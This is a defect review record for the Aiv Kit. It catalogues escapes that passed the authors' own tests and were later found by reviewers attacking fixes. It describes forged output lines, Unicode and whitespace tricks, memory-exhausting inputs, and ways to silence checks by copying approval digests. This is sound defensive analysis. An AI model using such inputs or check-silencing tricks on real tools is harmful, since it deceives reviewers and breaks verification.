# What did passing tests miss?

**Review record · 22 December 2026 · Edition 4.** Five agents each built one roadmap item on its own branch. Every branch arrived with a passing suite and a confident report. Reviewers who had not written the code then found 16 defects that sent a branch back, and a seventeenth in the released Kit. All five branches merged after a third round. The [reproductions](../../bench/escapes/README.md) are kept with the commit where each one escaped. A sixth command was reviewed later the same day and is recorded under [Comparing two targets](#comparing-two-targets). The counts and scores on this page cover the first 17 only. Programs on this page keep the syntax of the commit that was reviewed.

This page records what escaped, sorts it into five patterns and asks what Aiv could do about each. The sorting and the scores are one reviewer's judgement. No fresh author trial was run.

| Measure | Value |
|---|---|
| Branches, all cut from `fb584f8` | 5 |
| Lines added at the reviewed commits | 6,113 Rust, 811 Erlang, 77 Aiv, 4,850 tests |
| Offline tests passing on each branch, as its author reported | 4,367 to 4,387 |
| Defects found by the authors' own tests | 0 |
| Defects found in round one | 11, in 5 of 5 branches |
| Defects found in round two, after the fixes | 5, in 4 of 5 branches |
| Found in the released Kit while writing this page | 1 |
| Branches merged after round three | 5 of 5 |
| Recorded cases still open on the merged Kit | T1, and K5, a limit that its author declared |
| Open after K5 was closed on 22 December | T1, and K7, found by attacking that fix |
| Found later, in the comparison with recorded replies | 19, and S19 is open |
| Found after that, in what the Kit prints | 3, all fixed. Other messages can still do what P3 did |
| Found in the contract files | 29, C1 to C29, all fixed |
| Found by the audited trial of 23 December and by three more authors after it, in what the Kit tells an author or an approver | 12, A1 to A12, all fixed |
| Found later, in the unreleased Edition 5 | 3, all fixed |
| Found in the same syntax before it landed | 6, all fixed |
| Found by the owner after a publication | 1, [the name of a private project](#a-private-name-in-the-public-book), fixed |
| Found in the review of that fix | 10, all fixed |
| Found in the reviews of the Aiv UI library | 17. Fourteen are fixed or withdrawn with the rule that had them, and three are open |
| Found by the tests with a database, after the functions for a list were merged | 2, [G1 and G2](#a-wrong-answer-on-one-target), both fixed |
| Found while the seals of a service got their final format | 1, [M7](#a-name-behind-a-digest), fixed |
| Known as a rule that only the operator could keep, and shown as a leak when each person got a number | 1, [M8](#a-name-that-somebody-else-gets), fixed for people in the database |
| Found by asking two services that differ in one datum | 3, [M9 to M11](#what-a-number-and-a-refusal-tell), fixed |

## What happened

Each author ran its own tests and reported them green. Running the same suites again confirmed the numbers and found nothing.

The owner then asked what a payment command was doing inside the Kit. That question found the first escape. After it, each branch got one reviewer with a different task: use the command as an author would and try to break it, without trusting the tests. Every branch had at least one defect. The authors fixed them and reported the fixes. New reviewers attacked the fixes. Four of the five branches still had a defect of the same family, one step away from the case that had been fixed.

| Found by | Escapes |
|---|---|
| The author's tests | 0 |
| The owner, asking what a command was for | 1 |
| Using the command by hand | 1 |
| A reviewer told to break it | 14 |
| Carrying one escape over to the released Kit | 1 |

Round three used no new reviewer. The recorded inputs became the gate: `AIVK=path/to/bin/aivk sh bench/escapes/replay.sh` judged each branch in seconds. One person then applied the [three probes](#three-probes-that-need-no-model) to the area that each fix had touched. [Round three](#round-three) gives the counts.

Eight of the nine reviewer runs recorded their size: between 142,000 and 194,000 tokens, 159,000 on average. Every run confirmed at least one defect.

## The escapes

"Fixed" means that the reproduction, or the test that now covers a case without one, gets the right answer on the merged Kit, `07c25c2`.

| Id | Command | What was accepted | Pattern | State |
|---|---|---|---|---|
| R1 | `aivk repair` | An unapproved call got its own export written into `aiv.toml` | Boundary | Fixed |
| R2 | `aivk repair` | `min_votes` became `max_votes` as the only repair offered | Yes without looking | Fixed |
| R3 | `aivk repair` | An edit made during the write was erased | Unlisted event | Fixed |
| R4 | `aivk repair` | A correct name with a missing import became its neighbour | Yes without looking | Fixed |
| K1 | `aivk check-rule` | The actor, once copied into a record, was no longer followed | Another shape | Fixed |
| K2 | `aivk check-rule` | A deleted ownership check passed | Yes without looking | Fixed |
| K3 | `aivk check-rule` | A new effect grant was reported as `same_as_baseline` | Yes without looking | Fixed |
| K4 | `aivk check-rule` | A deleted check on a stored owner passed with no cases | Yes without looking | Fixed |
| D1 | `aivk reading compare` | Three disagreements were shown as one | Wrong model | Fixed |
| D2 | `aivk reading compare` | A small request was refused as too large | Wrong model | Fixed |
| D3 | `aivk reading check` | Rows that can never fire counted as covering a sentence | Yes without looking | Fixed |
| D4 | `aivk reading compare` | The same rule written as an allow-list hid a decision | Another shape | Fixed |
| L1 | Server list | One slow row turned the whole page into an error | Unlisted event | Fixed |
| O1 | Outbound calls | A payment command lived in the Kit, and a wildcard absorbed a timeout | Boundary | Redesigned |
| O2 | Outbound calls | `Unknown` was hidden in a guard, in a tuple or in one branch | Another shape | Fixed |
| O3 | Outbound calls | A settled delivery could be selected and sent again | Unlisted event | Fixed |
| T1 | `aivk check`, released | A `Result` is dropped in the same three shapes | Another shape | Open on `fb584f8` |

## Five patterns

### Yes without looking

Six escapes. The command printed a success for something it never examined. `check-rule` printed `ok: true` beside an operation with `cases: 0`. It printed `same_as_baseline` after comparing two of the settings that grant authority. `reading check` counted a sentence as covered by a row that no input reaches. `repair` offered the only neighbour that type-checked.

In each case the fallback answer of the code was yes. The author listed the bad situations it thought of. Everything else passed.

### The same program in another shape

Four escapes. The check recognised one spelling of a program and missed an equivalent one.

| Check | Spelling it caught | Spelling that passed |
|---|---|---|
| Follow the actor | `who.name == expense.author` | `let w = domain.Person(who.name, True)`, then `w.name == expense.author` |
| Keep `Unknown` visible | `_ -> failed(p)` | `_ if result == outbound.Unsent(outbound.Denied) -> ...`, or `#(result, "failed")` and then `.1` |
| Handle a `Result` | `let _ = ~e"bad"` | The same value used in only one of two rows |
| Count open decisions | Three refusals and `_ -> True` | One permission and `_ -> False` |

The pass that guards `Unknown` names 8 of the 24 forms an expression can take and leaves the rest to a catch-all. The [archived inventory](https://github.com/aiv-lang/aiv/blob/v0.3.1-dev.3/docs/research/tour.md#inventory) counts several spellings for 33 of 147 sampled operations. Every extra spelling is one more shape that each check must remember.

### An event nobody listed

Three escapes. The code had a row for success and a row for failure. Something else happened. A second process wrote during a repair. A row worker was killed by its time limit, which is not an exception and so passed the `try`. A delivery was settled and still matched the selector that had triggered it.

This is the pattern that `Unknown` was introduced for, found one level down in the host.

### A boundary crossed

Two escapes. A repair edited the operator's contract so that a call compiled. The outbound branch built a payment command into the Kit. Both contradict [principle 3](principles.md#3-separate-implementation-freedom-from-authority) and the table that says where each solution belongs. Neither author asked the eight questions before writing code.

### A wrong model

Two escapes. `reading compare` grouped disagreements by which replies stood on each side. It also tried every number on every integer field. Both were the wrong design, and no test of the author's showed it.

### The fix closed the case and not the pattern

R2 led to R4, K2 to K4, D1 to D4 and O1 to O2. Each author fixed what the report named, added a test for that input and stopped. The next reviewer found the neighbour. Proposals that name single cases will repeat this, so the ones below are about patterns.

## Round three

Each author fixed its second list and reported again. This time the gate was the corpus and the probes, applied by one person.

| Branch | Recorded cases | Probes | Result |
|---|---|---|---|
| `aivk repair` | 5 of 5 closed | 5 near names of another meaning, 3 exact names that exist elsewhere in another form, 1 real typo applied, 1 stale apply, 1 clean project | All held. The typo was repaired, `aiv.toml` did not change and the stale apply wrote nothing |
| `aivk check-rule` | 6 of 6 closed | 10 rewrites of the ownership check with thin cases and 7 with honest cases, 1 empty case list | All held. Two legitimate rewrites passed. Then 2 of 3 new granting conditions passed |
| Outbound calls | 3 of 3 closed | 27 attempts to hide, store or drop an outcome | 13 refused with `T005`, 2 legitimate programs accepted, 1 accepted by design, 1 legitimate program refused, 10 inconclusive |
| `aivk reading` | 4 of 4 closed | 13 spellings of two rules, 4 comparisons of equivalent rules, 5 empty or degenerate inputs, 2 removed conditions, 5 other program shapes | All held. Equal spellings gave the same three decisions with the same `where`. Four shapes were refused with a code that says how to write the rule |
| Server list | No input | The live suite | 3 of 3 passed on PostgreSQL 19 |
| Delivery | No input | The live suite | 11 of 11 passed. One test counts the attempts that the provider saw |

The program accepted by design names `Unknown` beside `Unsent` in one row. The rule makes `Unknown` visible. It does not choose the answer. The legitimate program that was refused passes the outcome from a variable row to a function that matches all four rows. The rule asks for the `Unknown` row first, which is strict and safe. The ten inconclusive attempts tried a record field, a function value, a pipe and text interpolation. The compiler refused each for another reason, in several cases the reviewer's own syntax, so they show nothing about the rule.

**K5, the one new case.** `check-rule` prints `ok: true` and `same_as_baseline` for a rule with one more row, `input.title == "admin" -> Ok(...)`, placed before the ownership check. It prints the same when the check becomes `ctx.actor == old.owner || input.title == "admin"`. The count of actor comparisons did not change and no case uses that title. The author of the branch had reported this as a limit, so it is not an escape. It is recorded because it is K2 and K4 a third time: the check counts what it knows how to count. A new comparison of the actor with a constant was refused with K007, because variants exist for actor comparisons only.

Two ways to close K5 follow from this page. Give every condition of a covered operation the three variants that actor comparisons get now. Or compare the approved rule and the new one as two readings and report each input where only the new one grants. `aivk reading compare` already does that for two authors.

One limit of `aivk reading` showed in the probes. Two files with the same content count as two replies that agree. The command refuses the same file twice, but it cannot tell whether two replies were written independently.

The five branches merged with K5 and T1 open and visible: `sh bench/escapes/replay.sh` prints `18 closed, 5 open` and exits 1 on the merged tree.

## Closing K5

K5 was closed the same day with a new step, [Changes](records.md#check-the-rule-with-independent-cases), and the code K009. The first version did what the paragraph above proposes. It undid each difference from the approved rule and required a case to notice. Both recorded inputs then failed as they should. Its author applied the [three probes](#three-probes-that-need-no-model) to it before anybody else could, with 47 rewrites of the approved rules. The fix had the defect it was written to close, three times.

| Version | What it required | What passed it |
|---|---|---|
| 1 | A case whose answer changes when one difference is undone | `!(ctx.actor != old.owner && input.title != "admin")` in place of the ownership check. Undoing any one token gave a rule that some case told apart, so every token counted as noticed |
| 2 | The undone build must bring back the approved answer | The same row beside a wanted change, where a half undone build matched the approved answer by chance. And a new row beside a dropped condition, which the comparison of the two texts had joined into one difference |
| 3 | Rows compared one by one. A build counts only if each answer is the approved one or the new one. Parts that fail alone go back together | The same row beside a wanted change, again. No part stood alone, all went back together, and the case for the wanted change noticed the group |
| 4, merged | Version 3. Each new comparison made to hold always and then never. Each value of a changed row tried in every supplied case, for each actor | `[#("admin", 7), #("urgent", 1)]` as a list of allowed pairs, with a case for `urgent`. Kept as K7 |

Versions 1 to 3 were never committed, so their failures cannot be replayed. They are recorded here from the session that wrote them. Two of those rewrites are kept as K6. Three more inputs of K6 were written together with version 4 and show only that it refuses them. All six inputs print `same_as_baseline` on `3723904`. No model wrote an attack and no reviewer saw the fix first.

Three things follow.

- [A verdict that says what it examined](#a-verdict-says-what-it-examined) is what made each hole visible. `authority.changes` named the parts that had gone back together and the one case that noticed all of them. A report that said only `ok` would have hidden versions 1 to 3.
- A check that asks whether a case notices this text follows the spelling, as in [the same program in another shape](#the-same-program-in-another-shape). Version 4 also asks whether the approved rule and this one disagree near a case, and that does not depend on how the rule is written. It is what refuses a value hidden in a list or in a pattern.
- K7 does not close by trying more values. An Aiv rule is rows of comparisons over a finite record, so the inputs on which two rules can differ are bounded by the comparisons that both name. A Kit that enumerated those would decide the question instead of sampling it. That is not built.

After the fix the script prints `25 closed, 4 open`: T1 three times and K7.

## Thirteen more, in the comparison with recorded replies

`aivk check` learned to [compare an outbound declaration with recorded replies](outbound.md#compare-the-declaration-with-recorded-replies) on another branch the same day. It merged from `fa408c2` with a passing offline suite. One reviewer then read it and ran it as an author would, and found S1 to S3. A second reviewer attacked the fix. It ran 69 raw replies over TLS and through the check without a difference, and found S4 and S5. A third attacked the approval that the fix for S2 had added, and found S6 to S10. A fourth went back to the refusals and found S11 to S13. The tables and counts above cover the first 17 escapes and do not include these.

| Id | Command | What was accepted | Pattern | State |
|---|---|---|---|---|
| S1 | `aivk check` | A sample that states 2,000,000 bytes, 80 header lines or two framings passed as `Answered`. The same reply was `Unknown` over TLS | Yes without looking | Fixed |
| S2 | `aivk check` | An empty file, samples commented out, a table without a sample and a file in the place of `samples/` printed the plain `OK` line | Yes without looking | Fixed |
| S3 | `aivk check` | A documented request matched another request: `item.sku` for `sku` inside `item`, no body for a body, `null` for an absent key | Another shape | Fixed |
| S4 | `aivk repair`, `suggest`, `evidence`, `inspect` and 28 more command lines | A tree that `aivk check` refuses with N104. `repair` printed `"diagnostics":[],"ok":true` and `evidence` recorded `pass` | Yes without looking | Fixed |
| S5 | `aivk check` | `code:String?@error.kode` passed beside a sample that holds `error.code` | Yes without looking | Fixed |
| S6 | `aivk inspect --samples` | A reply named `accepted · Answered`, a line break and two more lines was listed as three replies. Terminal sequences passed through | Boundary | Fixed |
| S7 | `aivk inspect --samples` | `status` renamed to `state` in every body and in the declaration gave the same listing, under a sentence that said the operator had read every reply | Yes without looking | Fixed |
| S8 | `aivk check` | Four samples passed and nothing said that the declared refusal was never read | Yes without looking | Fixed |
| S9 | `aivk repair` | Beside a failing sample the repair of a typo was withheld, because the tree would still fail | Wrong model | Fixed |
| S10 | `aivk check`, `aivk inspect --samples` | A manifest that was valid one commit before got the generic N101, and the command that gives the new form failed with it too | Unlisted event | Fixed |
| S11 | `aivk check`, `aivk inspect --samples` | A key of the request body with a line break wrote lines of its own into the refusal, a forged verdict and approval line among them. The refusal also printed the value | Boundary | Fixed |
| S12 | `aivk check` | The cause repeated the recorded `content-length`, here `ana@example.test · Answered` | Boundary | Fixed |
| S13 | `aivk inspect --samples` | `ord` and `ord` with an invisible letter had the same listing, and so had `1.0` and `1.00000000000000000001`. 150 blanks moved the rest of a value to what looked like a new line | Yes without looking | Fixed |
| S14 | `aivk check` and every command that compares samples | A reply of 100,000 nested lists took more memory than the machine had | Unlisted event | Fixed |
| S15 | The same commands | The script that compares went on after the Kit had been killed | Unlisted event | Fixed |
| S16 | The same commands | A named pipe in `samples/` made the Kit wait for ever | Unlisted event | Fixed |
| S17 | `aivk check` | 15 replies, none too large, were refused with the advice to record a smaller reply. An author who follows it never gets done | Another shape | Fixed |
| S18 | The book | It said that every reply of 1 MiB is compared and every flat one listed. Ordinary rows with many optional fields are not | Yes without looking | Corrected |
| S19 | `aivk check` and every command that compares samples | The Kit reads a file of `samples/` whole, of any size, before a limit counts | Unlisted event | Open. One file is refused above 64 MiB. All files together and the memory of the TOML parser have no limit |

**S1.** The chapter had a section named "One decoder". Its author had split the host's reply function and called the second half, so the first half never saw a sample. One sentence said that framing stayed outside. The sample format still accepted the headers that the check ignored. The fix removes the split. The check now writes the sample as the bytes of a response and enters where a live call enters. A test compares 20 replies on both paths.

**S2.** The lesson for N104 told an author to keep the recording, and nothing noticed when the author did not. The manifest now states the digest of the approved file. The report names each call without a sample.

The first fix for S2 left the same door open from the other side. Its refusal ended with `an operator approves samples = "e3b0c442…"`, the exact value that silences it. An author who wanted the check to pass could copy that line, here the digest of an empty file. A refusal now never prints what would clear it. The line comes only from `aivk inspect --samples`, which names every reply, its outcome and each call without one, says how many replies the manifest stated before, and gives no line for an empty file. The manifest states the count beside the digest, so a shrunken file is visible in its diff. An agent that may edit the manifest can still run that command. The approval is worth what the review of `aiv.toml` is worth.

**S3.** The runner flattened both bodies into dotted paths and looked up only what the sample stated. It now compares the two decoded bodies as values.

Before committing the fix, its author looked for neighbours of the three reported cases and found six. Each is refused and tested:

- two spellings of one header name, of which one silently won
- a line break inside a header value, which added a header that the sample did not show
- `content-encoding = "gzip"` beside a readable body, which no provider sends
- a repeated key in a stated request body, of which the last one won
- a changed `expect`, which cleared N104 without touching the recorded body
- a request that states only its inputs, which compared nothing. It replays as `samples/nothing.toml`

All 12 recorded inputs print `OK` on `fa408c2`. `sh bench/escapes/replay.sh` prints `25 closed, 17 open` there and `38 closed, 4 open` with the fix: K7 and T1 three times.

**S4.** The comparison lived in one `matches!` in `main.rs` that named the commands with it. Its author added `run` and `dispatch` later, after asking which command sends. Nobody asked which command gives a verdict. The gap was older than the comparison. `suggest` never compiled `infra/`, so on `fa408c2` it also prints `"ok":true` for a tree that `aivk check` refuses with I000. Eight places compiled `infra/` for themselves, and others left it out.

The fix is [one definition](outbound.md#one-verdict-for-every-command) and not two more names in the list. Three things would have stopped the pattern:

- **The parts are a parameter.** `check_config` now takes `infra/` and `samples/`, so a caller that leaves one out does not compile. Before, forgetting looked the same as deciding.
- **The commands are enumerated by the program and not by the author.** The new test reads `aivk help`. Before the fix, 32 of the 38 rows that ran did not notice the sample.
- **An exception has a name.** `check_without_samples` is for the operator who looks at or stops what runs, or who reviews new samples. It has one caller.

`aivk decide --output` showed the same gap from the other side. It copied `infra/` into the new project and would have left `samples/` behind.

**S5.** An absent optional field was a normal value, so nobody had to explain it. N104's own lesson told an author to mark a field with `?`, which silenced it. [A declared field now needs a reply that fills it](outbound.md#a-field-that-no-reply-fills), and the lesson says when `?` is right.

S5 prints `OK` on `fa408c2`, and the four commands that the script replays for S4 accept the tree there. Both are closed now.

**S6 to S10.** S6, S7 and S10 came with the approval step and are open on `e861402`. S8 is as old as the comparison, `fa408c2`. S9 came with the fix for S4. Before it, `aivk repair` offered the edit and said nothing about the sample.

| Id | What would have stopped the pattern |
|---|---|
| S6 | Text that was read and text that is shown are two types. `Listing` takes literals, numbers and `Foreign`, so a name from a file does not compile as a line. One module now writes what the Kit prints, and a test searches the sources for a print anywhere else |
| S7 | A listing that claims to be complete is tested as a function: change the input, and the output must change. The test does that for each word and number of a sample file |
| S8 | The report counts what passed. It has to start from what was declared and subtract what was seen |
| S9 | A failure needs to say what it depends on. The samples do not depend on the sources, and the comparison no longer takes a checked project, so its type says so |
| S10 | A change to a form that a Kit has written needs the old form as a test input on the day it changes |

S6 and S7 are the third time that the fix for S2 left a door open: first the digest in the refusal, then a listing that the file could draw, then one that did not show what was approved. Each was found by asking what the person at that step can see. None was found by the author's tests, which asked whether the command refuses.

**S11 to S13 are S6 again.** The fix for S6 had introduced a type for foreign text and used it for the listing. The refusals were built in the Erlang runner, which joined recorded keys into finished sentences, and the Kit took those sentences as its own words. S11 is as old as the comparison, `fa408c2`. S12 came with the fix for S1 and S13 with the fix for S7. All three are open on `b430877`.

Three fixes in a row had closed the reported place. Each author had asked where the reported text came out. The question that stops the pattern is what an output accepts:

- **The type sits at the exit and not at the source.** Before, a string was fine until somebody remembered that it was foreign. Now an output takes no string. A message still does, and [the next review](#three-more-in-what-the-kit-prints) came in there. When the type was introduced, the compiler named eleven functions that passed any text on as if it were the Kit's own words.
- **A program that reports to the Kit sends data and not sentences.** The runner now marks what it read. If it forgets, its words come out in quotes, which is ugly and safe.
- **What may appear is a list, and what may not is everything else.** S13 got through a list of forbidden characters. Unicode has invisible characters that count as letters, so a rule by category lets them in too.
- **The test walks the places and not the findings.** It puts the same hostile text wherever text can stand. While it was written it failed on this fix as well: a long value that went on in the next line began that line with the forged row. Each piece now has its own quotes.

**S14 and S15 were found by the machine and by no reviewer.** On 23 December 2026 three runs took the development machine down. Its disk was full of swap. Five processes had taken 21 to 43 GB each. All five were the script that compares samples, all five had lost the Kit that started them, and each had the same reply: 100,000 lists, one inside the other, in 200 KB. That reply came from a test of contract files that asks whether any file can stop a command.

- **The line that grew** gave each value its path, and copied the path at each level. For a list that is 100,000 deep these are 5,000,000,000 numbers. The line came with the listing for whoever approves replies, `a00c04da`, one day before, and is in dev.3, dev.4 and dev.5. A file of 20 KB takes 2 GB.
- **`max_bytes` was no limit.** The list of values was made for `inspect --samples`, by every command, and also for a reply that the host refuses as too large.
- **The author did not look at what was left.** An alarm ended the Kit after eight seconds. It ended the Kit and nothing else. No test looked for the children of a Kit that had been killed.
- **The first check of the released Kit was wrong.** The lead wrote the reply again instead of taking the saved file, with the open brackets only. That is no JSON, the parser stopped before the line, and the released Kit seemed to be safe. The saved file showed the truth. A finding is checked with the input that made it.
- **The first fix refused good replies.** Each reply had 256 MB, and `check` refused an accepted one with 350,000 small records in 1 MiB, because it kept a note for each record. The listing refused a flat list of 520,000 numbers. Replies of other shapes than the reported one showed both before the fix was reviewed. The script now keeps one note for each declared field and writes each value as it finds it.

S16 came from the question that S14 left: what else can stop a command? Two questions for each program that the Kit starts would have found all three: what ends it if its input is hostile, and what ends it if the Kit is gone? These are the answers now. "Killed" is the time that the program went on after `kill -9` of the Kit.

| Program | Started by | Memory | Time | Killed |
|---|---|---|---|---|
| `samples.escript` | Every command that reads a project with samples | 256 MB of heap for a reply, and 256 MB for what is kept of all | 2 minutes | Ends at once |
| `cases.escript` | `aivk check-rule` | 8 MB | 400,000,000 steps for each run of the cases, and 60 seconds and more in all | 1.4 seconds |
| `witness.escript` | `aivk witness`, `aivk decide` | 8 MB | 2 seconds, and 8 with its start | 1.6 seconds |
| `apply.escript` | The dispatcher, for each operation of a delivery | 32 MB, **without texts** | 1 second, and 5 with its start | Not measured |
| `targets.escript` and the ARM64 programs | `aivk check-targets` | 512 MB for each case on OTP | 10 minutes in all | Ends at once |
| `curl` | The Hex checks and `aivk prepare` | 1 MiB of reply | 10 and 60 seconds | Goes on until then |
| The compiled comparisons of `aivk reading` | `aivk reading` | None | None. They hold comparisons only and always end | Not measured |
| `compile.escript`, `package.escript`, `link.escript`, `crypto_check.escript`, `docker` | `build`, `run`, `inspect --crypto` and the local database | None | None. Their input is written by the Kit | Not measured |
| The program of the author | `aivk run`, `aivk dispatch` | None | None | Not measured |

`cases`, `witness` and `apply` were run with a rule that never ends, one that grows a list and one that grows a text. `cases` and `witness` ended all three with their own refusal, and no run passed 110 MB. **`apply` is open:** its limit does not count texts, and a rule that doubles one took more than 3 GB before its second was over. The rule has to be in the deployed program for that.

**S17 to S19 came from the review of the fix for S14 to S16.** A fresh reviewer compared 476 pairs of commands with dev.5 and found no other difference, no hang and no script that stayed. What they found was in the words. S17 and S18 share a cause: **a limit was stated for one process, and it binds another one too.** The author had asked which reply is too large. Nobody had asked what the process that waits keeps of all of them, so one sentence stood for two causes and gave the advice for the wrong one. The book then repeated what the tests had shown and left out that the tests chose the shapes. S19 is the same question one step earlier: the Kit reads the file before the bounded process starts. **Its fix made the mistake again.** It limits one file, and its author wrote "Fixed". A reviewer put 60 files at that limit into `samples/` and the Kit took 3,578 MB.

A sentence about a limit now says what has it, what else counts against it, and what a reader does then. The numbers in [the chapter](outbound.md#limits-of-the-comparison) were measured for it.

## Three more, in what the Kit prints

The fix for S11 to S13 came with a claim about the whole Kit: no text from a file, an argument or a provider can start or reorder a line. A fifth reviewer tested the claim. For sample files it held: 22 placements of a secret in five commands leaked nothing, and 237 files gave no two different values with one listing. For the rest of the Kit it did not.

| Id | Command | What was accepted | Pattern | State |
|---|---|---|---|---|
| P1 | `aivk check` | An entry point with 60 blanks and `OK · 2 modules · 5 outbound samples` put that verdict on a line of its own on 80 columns | Boundary | Fixed |
| P2 | `aivk` and `aivc` with any argument | An unknown argument with U+202E, U+200B or U+2028 was repeated as it came, so its line could be turned around | Another shape | Fixed |
| P3 | `aivk check` | The entry point `main is declared. OK · 2 modules · 5 outbound samples` gives `A005 · Entry point main is declared. OK · 2 modules · 5 outbound samples is missing from modules.` | Boundary | Fixed |

All three are open on `ce0328c`. S13 had counted blanks in quoted text only. The arguments had a conversion of their own, which knew control characters and nothing else.

- **P1 needed two fixes.** Counting blanks closes the reported form. 60 dashes in their place still moved the verdict to the next line. The Kit now also ends its lines itself at a terminal. Through a pipe it cannot know the width, and [the dashes still work there](outbound.md#keep-the-evidence).
- **P2 has no conversion of its own any more.** After an error the argument parser reads the arguments again, converted like every other text, and that answer is the one shown.
- **P3 is fixed for the entry point, and about 200 messages are still built as strings.** A005 now has a text that is no name of a module in quotes. Each other message needs its fixed words and its quoted parts apart. Q501 in `dispatch.rs` and N105 in `runtime.rs` print the names of modules without quotes. Such a name can hold only small letters, digits, `_` and `/`, because it is also the name of a form.

**The guard had not been attacked.** The test that forbids other prints missed `println![`, a renamed `stdout`, `/dev/stdout`, `Box::leak`, `show::exact`, `panic!` and three crates. Two conversions had no test: with either removed, all 17 tests passed. The reviewer found both by breaking the code on purpose. An author can do the same before claiming a guard: remove it, and see which test fails.

## Eight in the Aiv UI library

**Historical review.** The library and its tests are preserved in [the last release that included them](https://github.com/adnumaro/aivlang/blob/f49f97c0d90e9cd02fc9ee21b28b78e095b9d0a9/docs/research/ui.md). Each result below refers to the version reviewed.

The review of the UI pull request pressed a button that nobody could see. The library is an Aiv source package with a web host in JavaScript. The first two defects were in the shared layout and in that host, from `75cfa72`, where they were first written down, to `7b4d186`. A question of the owner found the third while the fix was in review.

| Id | What was accepted | Pattern | State |
|---|---|---|---|
| U1 | Tab and Enter activated a button under an opaque layer of the same size | Yes without looking | Fixed |
| U2 | A click on a panel without an action activated the button below it, in the browser and on ARM64 | Yes without looking | Fixed |
| U3 | A button that paints nothing took the click meant for the visible button under it | Unlisted event | Fixed |
| U4 | A button whose only text is under a panel or outside the canvas still took that click. Found by the independent review of `4c33dde` | Another shape | Fixed |

Think of `Delete` under a confirmation panel. `layout.hit` looked for the last control at a point and skipped every layer that was not a control. The web host asked only whether a button had area inside the canvas.

**The author had seen both.** The browser check printed them as observations and passed, and the [chapter](https://github.com/adnumaro/aivlang/blob/f49f97c0d90e9cd02fc9ee21b28b78e095b9d0a9/docs/research/ui.md#covered-controls) listed them in a table as a known limit. This is [K5, N1 and N2](#comparing-two-targets) again: a declared limit that accepts something wrong is an escape that its author has already found. A check that prints a wrong result and exits 0 is the same thing in code. The two observations are now assertions.

**The rule existed twice.** The canvas limit was in the web host and the hit test was in Aiv, so neither could see that a control was half outside and half covered. Each host would have needed the same fix. Now the shared layout computes the open part of a control and both hosts read it.

**U3 is one step away from U2.** The fix asked what a person can see below a layer. It did not ask whether the layer itself can be seen, and its author wrote "a control always covers" as a rule. The owner asked whether the model allows a control that paints nothing. It did, in five spellings.

**U4 is U3 again.** The fix for U3 asked whether a control paints something in its rectangle. The rule needed another question, whether it paints something in the part that shows. The book already promised the second one. The author checked the promise with one scene, a child without room, and the reviewer tried two others.

Two things would have refused it.

- **A type.** The rectangle of a control and its open part are made of the same `design.Rect`. If only the covering rule could build a value of a type `Open`, and the test for paint asked for that type, the version with the whole rectangle would not have compiled. This is not built.
- **The promise as a check.** "No control is live unless its own paint shows" can be run on random views without knowing any scene. A fuzzer found the whole rectangle at view 45 of its first seed. The next escape shows what was wrong with it.

The same review found that ARM64 dropped texts that the browser drew. The [layout now decides](https://github.com/adnumaro/aivlang/blob/f49f97c0d90e9cd02fc9ee21b28b78e095b9d0a9/docs/research/ui.md#controls-that-paint-nothing) for both.

| Id | What was accepted | Pattern | State |
|---|---|---|---|
| U5 | An unfilled button whose letters were hidden still took the click meant for the visible `Delete`, on both surfaces. A second reviewer broke `a5d1d12` in three minutes | Wrong model | Fixed |

**U5 is U4 a second time.** The fix for U4 asked whether the paint shows, and took the box of a text for its paint. `Go` fills 20 pixels of a box of 200. Its letters were under a panel or off the canvas, and the rest of the box was open and empty. The fix closed the two scenes that had been reported and left their class open.

**The oracle was built from the code's own model.** The fuzzer had a painter of its own, written apart from the layout. It also took the box of a text for its paint. So 7,500 views agreed, and the agreement was reported as evidence. Two programs with one false idea agree on every input. A check must ask something that does not share the idea. Here that is the frame: the pixels of each surface. The new check failed on `a5d1d12` in 102 of its first 480 views.

What Aiv could have refused:

- One proposal is to compute the area that takes a press from the same list that is drawn, so that the two cannot disagree. They already came from one list. The list said "this text in this box", and nobody can tell from it which pixels change. A shared list is not enough. **Every item in it must say exactly what it paints.** A fill does. A text did not.
- A type can say that. If only a fill or a letter box could be used as paint, and a caption gave neither until its letters were measured, the test against its box would not have compiled. This is not built.
- The pixel check cannot be fooled in this way, but it needs a surface. It belongs beside any rule about what a person sees.

The attack on this fix, before review, found five more holes of the same class. Three were colors: a white button on white, letters in the color of the button below and a child that hid the only visible part of its own button. One was a root without a fill. One was a browser that drew a padded text wider than its box. All are fixed and have a case. A label made only of tag characters was a sixth, first declared as a limit and then closed for the whole range. Labels of 23 unassigned code points [stay open](https://github.com/adnumaro/aivlang/blob/f49f97c0d90e9cd02fc9ee21b28b78e095b9d0a9/docs/research/ui.md#limits-of-the-rule).

| Id | What was accepted | Pattern | State |
|---|---|---|---|
| U6a | Letters under other text of the same color. Unfilled `Delete` over filled `Delete all` took every press, on both surfaces | Wrong model | The rule was replaced |
| U6b | Letters painted over by a later text without a fill, on both surfaces | Wrong model | The rule was replaced |
| U6c | A page without a fill. The layout assumed white paper and ARM64 cleared to black | Boundary | Fixed. The paper is one constant |
| U6d | `#000019` on black and `#ffffe6` on white counted as visible | Wrong model | The rule was replaced |

A third reviewer broke `bab757b` in minutes. That version also cut short labels on ARM64, because its table gave the letter `I` less room than the font needs.

**Three fixes, three breaks.** U4, U5 and U6 are one mistake at three depths: first the box of a control, then the box of a text, then the letters. Each fix answered "can a person see it?" a little better, and each passed its own oracle. The question was wrong. Ink of the same color, near colors, the shapes of letters and fonts are perception, and no layout computes perception. The [rule](https://github.com/adnumaro/aivlang/blob/f49f97c0d90e9cd02fc9ee21b28b78e095b9d0a9/docs/research/ui.md#covered-controls) now decides by boxes, fills and order, and an ambiguous point has no owner. It gives up more buttons than a person would, and it names each one.

What Aiv could have refused:

- **A promise that the program cannot compute.** "What a person cannot see, they cannot activate" reads like a rule and has no function behind it. Each check tested a stand-in for it. A rule in the book should name the function that decides it, and the check should be a second way to compute that same function. Here [the oracle](https://github.com/adnumaro/aivlang/blob/f49f97c0d90e9cd02fc9ee21b28b78e095b9d0a9/docs/research/ui.md#an-oracle-that-shares-nothing) does that. The pixels are a third.
- **A view with two owners.** The layout knows that two controls share a point. If `layout.project` returned its faults with the items, and a host had to handle them the way a caller must handle `Unknown`, a view like that could not be drawn in silence. Today `layout.faults` is a separate function that a test has to call. This is not built.

| Id | What was accepted | Pattern | State |
|---|---|---|---|
| U7a | With the canvas on half a pixel, or scaled down, the pixel between two buttons showed one and activated the other. Chromium only, and in `v0.3.0-dev.3` too | Boundary | Fixed |
| U7b | A finger on a large button, five pixels from a thin one, activated the thin one. Chromium only, and in `v0.3.0-dev.3` too | Boundary | Fixed |
